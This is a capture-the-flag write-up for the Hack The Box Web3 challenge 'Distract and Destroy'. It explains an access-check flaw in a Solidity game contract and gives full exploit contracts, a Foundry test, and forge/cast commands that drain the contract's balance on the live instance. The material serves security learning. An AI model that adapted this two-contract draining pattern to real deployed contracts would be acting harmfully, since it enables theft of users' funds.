# Distract and Destroy - Web3 Challenge Writeup

## Challenge summary

The goal is to make the `Creature` contract's balance reach zero.

```solidity
function isSolved() public view returns (bool) {
    return address(TARGET).balance == 0;
}
```

The `Creature` starts with 1000 life points and 10 wei, and loot is impossible until
`lifePoints == 0`.

## Vulnerability

`Creature.attack` contains two checks:

```solidity
if (aggro == address(0)) {
    aggro = msg.sender;
}

if (_isOffBalance() && aggro != msg.sender) {
    lifePoints -= _damage;
}
```

The exploit uses the following properties:

- `tx.origin` is the wallet that initiated the transaction.
- `msg.sender` is the contract making the current call.
- The first caller becomes `aggro`.
- Damage is applied only when the caller is not `aggro` and
  `tx.origin != msg.sender`.

Calling `attack` directly from the player's wallet would set `aggro` to the player.
A second player contract would then be `msg.sender == aggro`, so `_isOffBalance`
would be false for the damage condition.

## Exploit

The solution uses two separate contracts:

1. `Distractor` calls `attack(0)` and becomes `aggro`.
2. `Destroyer` calls `attack(1000)` from a different contract.
   - `aggro != Destroyer`
   - `tx.origin` is the player
   - `msg.sender` is `Destroyer`
   - therefore 1000 damage is applied
3. `Destroyer.loot()` transfers the Creature's 10 wei to `Destroyer`.
4. `Destroyer` forwards the balance to the original player.

The implementation is [Exploit.sol](./Exploit.sol).

```solidity
contract Distractor {
    function distract(Creature target) external {
        target.attack(0);
    }
}

contract Destroyer {
    address payable private immutable owner;

    constructor(address payable owner_) {
        owner = owner_;
    }

    receive() external payable {}

    function destroy(Creature target) external {
        target.attack(1000);
        target.loot();

        payable(owner).transfer(address(this).balance);
    }
}

contract Exploit {
    constructor(Creature target) {
        Distractor distractor = new Distractor();
        distractor.distract(target);

        Destroyer destroyer = new Destroyer(payable(msg.sender));
        destroyer.destroy(target);
    }
}
```

`receive()` is required because `Destroyer` receives 10 wei when `Creature.loot()`
transfers it.

## Reproduce locally

The following is a minimal Foundry verification project. It does not require
`forge-std`.

```bash
mkdir -p /tmp/distract-and-destroy/src
cp \
  /home/redkite/HTB/blockchain/blockchain_distract_and_destroy/{Creature.sol,Setup.sol,Exploit.sol} \
  /tmp/distract-and-destroy/src/
```

Create `/tmp/distract-and-destroy/foundry.toml`:

```toml
[profile.default]
src = "src"
test = "src"
solc_version = "0.8.13"
```

Create `/tmp/distract-and-destroy/src/Exploit.t.sol`:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Setup} from "./Setup.sol";
import {Exploit} from "./Exploit.sol";

contract ExploitTest {
    receive() external payable {}

    function testSolve() public {
        Setup setup = new Setup{value: 1 ether}();
        new Exploit(setup.TARGET());

        require(setup.isSolved(), "challenge not solved");
    }
}
```

Run:

```bash
forge test --root /tmp/distract-and-destroy -vvvv
```

Expected result:

```text
[PASS] testSolve()
1 passed; 0 failed
```

## Solve the live instance

The live instance provides two values:

- `SETUP`: address of the deployed `Setup` contract
- `TARGET`: address returned by `Setup.TARGET()`
- `RPC`: the challenge RPC endpoint
- `PRIVATE_KEY`: private key for the wallet used to deploy the exploit

Set them in the shell:

```bash
export RPC="<challenge-rpc-url>"
export PRIVATE_KEY="<challenge-private-key>"
export SETUP="<setup-address>"
```

Get the target address:

```bash
export TARGET=$(cast call "$SETUP" "TARGET()(address)" --rpc-url "$RPC")
echo "Target: $TARGET"
```

Confirm that the contract is initially unsolved:

```bash
cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC"
```

Deploy [Exploit.sol](./Exploit.sol). Its constructor performs the entire attack:

```bash
cd /home/redkite/HTB/blockchain/blockchain_distract_and_destroy

forge create Exploit.sol:Exploit \
  --rpc-url "$RPC" \
  --private-key "$PRIVATE_KEY" \
  --constructor-args "$TARGET"
```

Verify the result:

```bash
cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC"
```

The final value must be `true`:

```text
true
```

## Finding the flag

Solving the target makes `Setup.isSolved()` return `true` and empties the
Creature contract. For a Hack The Box instance, this state is what the challenge
checker recognizes. Submit or refresh the challenge in the platform; the checker
will reveal the flag for the solved instance.

Do not confuse the challenge's `isSolved()` flag with the final HTB flag. The
flag is a platform-provided value, not stored in or derived by `Creature`.
